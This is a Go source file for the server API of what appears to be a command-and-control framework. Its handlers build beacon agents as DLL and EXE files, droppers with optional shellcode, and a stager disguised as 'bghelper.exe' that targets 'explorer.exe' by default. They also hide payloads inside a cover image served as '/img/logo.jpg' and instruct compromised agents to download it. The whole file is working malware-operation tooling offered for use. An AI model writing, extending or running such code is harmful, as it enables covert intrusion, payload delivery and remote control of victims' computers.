package api

import (
	"bytes"
	"context"
	"fmt"
	"io"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"server/db"
	"server/stage"
	"server/tasks"
)

func stageFileInfo(path string) (int64, bool) {
	fi, err := os.Stat(path)
	if err != nil {
		return 0, false
	}
	return fi.Size(), !fi.IsDir()
}

func stageEndpoint() string {
	ls, err := db.ListenerList()
	if err != nil {
		return ""
	}
	var chosen *db.Listener
	for i := range ls {
		if ls[i].Status != "active" {
			continue
		}
		if chosen == nil || ls[i].Protocol == "https" {
			chosen = &ls[i]
		}
	}
	if chosen == nil {
		return ""
	}
	scheme := chosen.Protocol
	if scheme != "https" && scheme != "http" {
		scheme = "https"
	}
	return fmt.Sprintf("%s://%s:%d/img/logo.jpg", scheme, chosen.Host, chosen.Port)
}

func (s *Server) stage(w http.ResponseWriter, r *http.Request) {
	if !method(w, r, http.MethodGet) {
		return
	}
	payloadSize, payloadOK := stageFileInfo(stage.PayloadPath())
	coverSize, coverOK := stageFileInfo(stage.CoverPath())
	outputSize, outputOK := stageFileInfo(stage.OutputPath())
	writeJSON(w, http.StatusOK, map[string]any{
		"dir":            stage.Dir(),
		"dir_abs":        absPath(stage.Dir()),
		"cover":          stage.CoverPath(),
		"payload":        stage.PayloadPath(),
		"output":         stage.OutputPath(),
		"cover_exists":   coverOK,
		"cover_size":     coverSize,
		"payload_exists": payloadOK,
		"payload_size":   payloadSize,
		"output_exists":  outputOK,
		"output_size":    outputSize,
		"endpoint":       stageEndpoint(),
	})
}

func (s *Server) stageAction(w http.ResponseWriter, r *http.Request) {
	action := strings.Trim(strings.TrimPrefix(r.URL.Path, "/api/stage/"), "/")
	switch action {
	case "payload":
		if !method(w, r, http.MethodPost) {
			return
		}
		if !s.uploadStageFile(w, r, stage.PayloadPath()) {
			return
		}
		writeJSON(w, http.StatusOK, map[string]any{"ok": true})
	case "cover":
		if !method(w, r, http.MethodPost) {
			return
		}
		if !s.uploadStageFile(w, r, stage.CoverPath()) {
			return
		}
		writeJSON(w, http.StatusOK, map[string]any{"ok": true})
	case "build":
		if !method(w, r, http.MethodPost) {
			return
		}
		img, err := stage.Build()
		if err != nil {
			fail(w, http.StatusBadRequest, err.Error())
			return
		}
		writeJSON(w, http.StatusOK, map[string]any{"ok": true, "size": len(img), "output": stage.OutputPath()})
	case "deploy":
		if !method(w, r, http.MethodPost) {
			return
		}
		var req struct {
			AgentID string `json:"agent_id"`
			URL     string `json:"url"`
		}
		if !decodeJSON(w, r, &req) {
			return
		}
		if req.AgentID == "" || !db.AgentExists(req.AgentID) {
			fail(w, http.StatusNotFound, "agent not found")
			return
		}
		url := req.URL
		if url == "" {
			url = stageEndpoint()
		}
		if url == "" {
			fail(w, http.StatusBadRequest, "no active listener — create/start one first or pass url")
			return
		}
		if err := tasks.ImageDownloadWithUrl(req.AgentID, url); err != nil {
			fail(w, http.StatusBadRequest, err.Error())
			return
		}
		writeJSON(w, http.StatusOK, map[string]any{"ok": true, "url": url})
	case "file":
		if !method(w, r, http.MethodGet) {
			return
		}
		var path string
		switch r.URL.Query().Get("name") {
		case "payload":
			path = stage.PayloadPath()
		case "cover":
			path = stage.CoverPath()
		case "output":
			path = stage.OutputPath()
		default:
			fail(w, http.StatusBadRequest, "unknown file")
			return
		}
		if _, err := os.Stat(path); err != nil {
			fail(w, http.StatusNotFound, "file not found")
			return
		}
		http.ServeFile(w, r, path)
	case "shellcode-list":
		if !method(w, r, http.MethodGet) {
			return
		}
		entries, _ := os.ReadDir("shellcode")
		names := make([]string, 0, len(entries))
		for _, e := range entries {
			if !e.IsDir() {
				names = append(names, e.Name())
			}
		}
		writeJSON(w, http.StatusOK, map[string]any{"files": names})
	default:
		fail(w, http.StatusNotFound, "unknown stage action")
	}
}

func (s *Server) uploadStageFile(w http.ResponseWriter, r *http.Request, dst string) bool {
	if err := r.ParseMultipartForm(128 << 20); err != nil {
		fail(w, http.StatusBadRequest, "multipart form required: "+err.Error())
		return false
	}
	file, _, err := r.FormFile("file")
	if err != nil {
		fail(w, http.StatusBadRequest, "file field is required")
		return false
	}
	defer file.Close()

	if err := os.MkdirAll(filepath.Dir(dst), 0o755); err != nil {
		fail(w, http.StatusInternalServerError, err.Error())
		return false
	}
	tmp, err := os.CreateTemp(filepath.Dir(dst), ".upload-*")
	if err != nil {
		fail(w, http.StatusInternalServerError, err.Error())
		return false
	}
	tmpName := tmp.Name()
	defer os.Remove(tmpName)
	if _, err := io.Copy(tmp, file); err != nil {
		tmp.Close()
		fail(w, http.StatusInternalServerError, err.Error())
		return false
	}
	if err := tmp.Close(); err != nil {
		fail(w, http.StatusInternalServerError, err.Error())
		return false
	}
	if err := os.Rename(tmpName, dst); err != nil {
		// Cross-device fallback.
		if err2 := copyFile(tmpName, dst); err2 != nil {
			fail(w, http.StatusInternalServerError, err2.Error())
			return false
		}
	}
	return true
}

func absPath(p string) string {
	if a, err := filepath.Abs(p); err == nil {
		return a
	}
	return p
}

func copyFile(src, dst string) error {
	in, err := os.Open(src)
	if err != nil {
		return err
	}
	defer in.Close()
	out, err := os.Create(dst)
	if err != nil {
		return err
	}
	defer out.Close()
	_, err = io.Copy(out, in)
	return err
}

func (s *Server) buildAgent(w http.ResponseWriter, r *http.Request) {
	if !method(w, r, http.MethodPost) {
		return
	}
	var req struct {
		Host   string `json:"host"`
		Port   int    `json:"port"`
		Target string `json:"target"`
	}
	if !decodeJSON(w, r, &req) {
		return
	}
	if req.Host == "" || req.Port < 1 || req.Port > 65535 {
		fail(w, http.StatusBadRequest, "host and port are required")
		return
	}
	target := req.Target
	if target == "" {
		target = "both"
	}
	if target != "dll" && target != "exe" && target != "both" {
		fail(w, http.StatusBadRequest, "target must be dll, exe or both")
		return
	}
	args := []string{req.Host, fmt.Sprintf("%d", req.Port), "--target", target}
	s.respondBuild(w, r, "agent", func(out io.Writer) (map[string]any, error) {
		if _, err := runBuildScriptTo(out, "beacon/build_agent.py", args...); err != nil {
			return nil, err
		}
		paths := []string{}
		if target == "dll" || target == "both" {
			paths = append(paths, "beacon/builds/agents/agent.dll")
		}
		if target == "exe" || target == "both" {
			paths = append(paths, "beacon/builds/agents/agent.exe")
		}
		return map[string]any{"paths": paths}, nil
	})
}

func (s *Server) buildAgentFile(w http.ResponseWriter, r *http.Request) {
	if !method(w, r, http.MethodGet) {
		return
	}
	name := r.URL.Query().Get("name")
	if name == "" {
		name = "agent.dll"
	}
	if filepath.Base(name) != name || strings.ContainsAny(name, `/\`) {
		fail(w, http.StatusBadRequest, "invalid file name")
		return
	}
	switch strings.ToLower(filepath.Ext(name)) {
	case ".dll", ".exe":
	default:
		fail(w, http.StatusBadRequest, "only .dll and .exe files are available")
		return
	}
	root, err := repoRoot()
	if err != nil {
		fail(w, http.StatusInternalServerError, err.Error())
		return
	}
	path := filepath.Join(root, "beacon", "builds", "agents", name)
	if _, err := os.Stat(path); err != nil {
		fail(w, http.StatusNotFound, "file not found")
		return
	}
	http.ServeFile(w, r, path)
}

func (s *Server) buildDropper(w http.ResponseWriter, r *http.Request) {
	if !method(w, r, http.MethodPost) {
		return
	}
	var req struct {
		Mode      string `json:"mode"`
		Host      string `json:"host"`
		Port      int    `json:"port"`
		Payload   string `json:"payload"`
		Shellcode bool   `json:"shellcode"`
	}
	if !decodeJSON(w, r, &req) {
		return
	}
	if req.Host == "" || req.Port < 1 || req.Port > 65535 || req.Payload == "" {
		fail(w, http.StatusBadRequest, "mode, host, port and payload are required")
		return
	}
	root, err := repoRoot()
	if err != nil {
		fail(w, http.StatusInternalServerError, err.Error())
		return
	}
	payload := req.Payload
	if !filepath.IsAbs(payload) {
		payload = filepath.Join(root, payload)
	}
	args := []string{"--mode", req.Mode, "--host", req.Host, "--port", fmt.Sprintf("%d", req.Port), "--payload", payload}
	if req.Shellcode {
		args = append(args, "--shellcode")
	}
	out, err := runBuildScript("loader/dropper/build_dropper.py", args...)
	if err != nil {
		writeJSON(w, http.StatusInternalServerError, map[string]any{"ok": false, "error": err.Error(), "output": out})
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"ok": true, "output": out})
}

func repoRoot() (string, error) {
	if env := os.Getenv("C2_ROOT"); env != "" {
		if _, err := os.Stat(filepath.Join(env, "beacon")); err == nil {
			return env, nil
		}
	}
	dir, _ := os.Getwd()
	for i := 0; i < 6; i++ {
		if _, err := os.Stat(filepath.Join(dir, "beacon")); err == nil {
			return dir, nil
		}
		dir = filepath.Dir(dir)
	}
	return "", fmt.Errorf("repo root not found (set C2_ROOT)")
}

func runBuildScript(script string, args ...string) (string, error) {
	return runBuildScriptTo(io.Discard, script, args...)
}

// runBuildScriptTo runs a build script and streams combined stdout/stderr to w
// as it is produced (used to expose live output through build jobs).
func runBuildScriptTo(w io.Writer, script string, args ...string) (string, error) {
	root, err := repoRoot()
	if err != nil {
		return "", err
	}
	scriptPath := filepath.Join(root, script)
	if _, err := os.Stat(scriptPath); err != nil {
		return "", fmt.Errorf("script not found: %s", scriptPath)
	}
	python := "python3"
	if _, err := exec.LookPath("python3"); err != nil {
		python = "python"
	}
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Minute)
	defer cancel()
	cmdArgs := append([]string{scriptPath}, args...)
	cmd := exec.CommandContext(ctx, python, cmdArgs...)
	cmd.Dir = root
	var buf bytes.Buffer
	if w == nil {
		w = io.Discard
	}
	out := io.MultiWriter(&buf, w)
	cmd.Stdout = out
	cmd.Stderr = out
	err = cmd.Run()
	if ctx.Err() == context.DeadlineExceeded {
		err = fmt.Errorf("build timed out after 10m")
	}
	return buf.String(), err
}

func (s *Server) buildStager(w http.ResponseWriter, r *http.Request) {
	if !method(w, r, http.MethodPost) {
		return
	}
	var req struct {
		Host   string `json:"host"`
		Port   int    `json:"port"`
		Secure *bool  `json:"secure"`
		Path   string `json:"path"`
		Target string `json:"target"`
		Out    string `json:"out"`
	}
	if !decodeJSON(w, r, &req) {
		return
	}
	if req.Host == "" || req.Port < 1 || req.Port > 65535 {
		fail(w, http.StatusBadRequest, "host and port are required")
		return
	}
	outName := req.Out
	if outName == "" {
		outName = "bghelper.exe"
	}
	if filepath.Base(outName) != outName || strings.ContainsAny(outName, `/\`) {
		fail(w, http.StatusBadRequest, "invalid output name")
		return
	}
	path := req.Path
	if path == "" {
		path = "/img/logo.jpg"
	}
	target := req.Target
	if target == "" {
		target = "explorer.exe"
	}
	secure := true
	if req.Secure != nil {
		secure = *req.Secure
	}

	args := []string{
		"--host", req.Host,
		"--port", fmt.Sprintf("%d", req.Port),
		"--secure", strconv.FormatBool(secure),
		"--path", path,
		"--target", target,
		"--out", outName,
	}
	s.respondBuild(w, r, "stager", func(out io.Writer) (map[string]any, error) {
		if _, err := runBuildScriptTo(out, "loader/exe_stager/build.py", args...); err != nil {
			return nil, err
		}
		return map[string]any{
			"paths": []string{"loader/exe_stager/builds/" + outName},
			"name":  outName,
		}, nil
	})
}

func (s *Server) buildStagerFile(w http.ResponseWriter, r *http.Request) {
	if !method(w, r, http.MethodGet) {
		return
	}
	name := r.URL.Query().Get("name")
	if name == "" {
		name = "bghelper.exe"
	}
	if filepath.Base(name) != name || strings.ContainsAny(name, `/\`) {
		fail(w, http.StatusBadRequest, "invalid file name")
		return
	}
	root, err := repoRoot()
	if err != nil {
		fail(w, http.StatusInternalServerError, err.Error())
		return
	}
	path := filepath.Join(root, "loader", "exe_stager", "builds", name)
	if _, err := os.Stat(path); err != nil {
		fail(w, http.StatusNotFound, "file not found")
		return
	}
	http.ServeFile(w, r, path)
}

// resolveBuildPayload maps a short build name or a repo-relative path to a
// payload file. Only build output directories and the staging directory are
// allowed so the web API cannot read arbitrary files.
func resolveBuildPayload(root, name string) (string, error) {
	name = strings.TrimSpace(name)
	switch name {
	case "", "stage", "payload.bin":
		return stage.PayloadPath(), nil
	case "agent.dll", "agent.exe":
		name = filepath.Join("beacon", "builds", "agents", name)
	case "bghelper.exe":
		name = filepath.Join("loader", "exe_stager", "builds", name)
	}
	if filepath.IsAbs(name) {
		return "", fmt.Errorf("absolute payload paths are not allowed")
	}
	clean := filepath.Clean(filepath.FromSlash(name))
	if clean == "." || clean == ".." || strings.HasPrefix(clean, ".."+string(os.PathSeparator)) {
		return "", fmt.Errorf("invalid payload path")
	}
	full := filepath.Join(root, clean)
	allowed := []string{
		filepath.Join(root, "beacon", "builds", "agents"),
		filepath.Join(root, "loader", "exe_stager", "builds"),
		filepath.Join(root, "server", "cmd", "staging"),
	}
	ok := false
	for _, dir := range allowed {
		rel, err := filepath.Rel(dir, full)
		if err == nil && rel != ".." && !strings.HasPrefix(rel, ".."+string(os.PathSeparator)) {
			ok = true
			break
		}
	}
	if !ok {
		return "", fmt.Errorf("payload must be under beacon/builds/agents, loader/exe_stager/builds or server/cmd/staging")
	}
	if fi, err := os.Stat(full); err != nil || fi.IsDir() {
		return "", fmt.Errorf("payload not found: %s", clean)
	}
	return full, nil
}

func (s *Server) buildImage(w http.ResponseWriter, r *http.Request) {
	if !method(w, r, http.MethodPost) {
		return
	}
	var req struct {
		Payload string `json:"payload"`
	}
	if !decodeJSON(w, r, &req) {
		return
	}
	root, err := repoRoot()
	if err != nil {
		fail(w, http.StatusInternalServerError, err.Error())
		return
	}
	src, err := resolveBuildPayload(root, req.Payload)
	if err != nil {
		fail(w, http.StatusBadRequest, err.Error())
		return
	}
	s.respondBuild(w, r, "image", func(out io.Writer) (map[string]any, error) {
		srcAbs, err1 := filepath.Abs(src)
		dstAbs, err2 := filepath.Abs(stage.PayloadPath())
		if err1 != nil || err2 != nil || srcAbs != dstAbs {
			if err := copyFile(src, stage.PayloadPath()); err != nil {
				return nil, fmt.Errorf("copy payload: %w", err)
			}
		}
		fmt.Fprintf(out, "[*] payload: %s\n", src)
		img, err := stage.Build()
		if err != nil {
			return nil, err
		}
		fmt.Fprintf(out, "[+] image built: %s (%d bytes)\n", stage.OutputPath(), len(img))
		return map[string]any{
			"size":    len(img),
			"output":  stage.OutputPath(),
			"payload": stage.PayloadPath(),
		}, nil
	})
}
